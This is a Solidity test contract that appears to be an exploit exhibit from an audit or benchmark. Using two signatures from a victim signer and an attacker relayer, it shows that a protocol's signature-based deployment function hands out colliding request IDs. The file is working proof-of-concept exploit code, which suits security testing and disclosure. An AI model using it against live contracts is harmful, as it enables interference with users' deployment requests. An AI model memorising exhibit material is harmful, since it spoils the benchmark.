// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address signer = vm.addr(0xA11CE);
        address relayer = address(0xBEEF);
        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("collision-project");
        string memory proposal = "base64Proposal";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";

        bytes memory sig1 = _signDeployment(pid, proposal, url1);
        bytes memory sig2 = _signDeployment(pid, proposal, url2);

        vm.startPrank(relayer);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url1, sig1);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequestWithSig(bytes32,string,string,bytes)",
                pid,
                proposal,
                url2,
                sig2
            )
        );
        vm.stopPrank();

        assertTrue(ok, "second signed deployment request should succeed");
        bytes32 req2 = abi.decode(ret, (bytes32));
        assertEq(req1, req2, "requestID collision");
    }

    function _signDeployment(bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
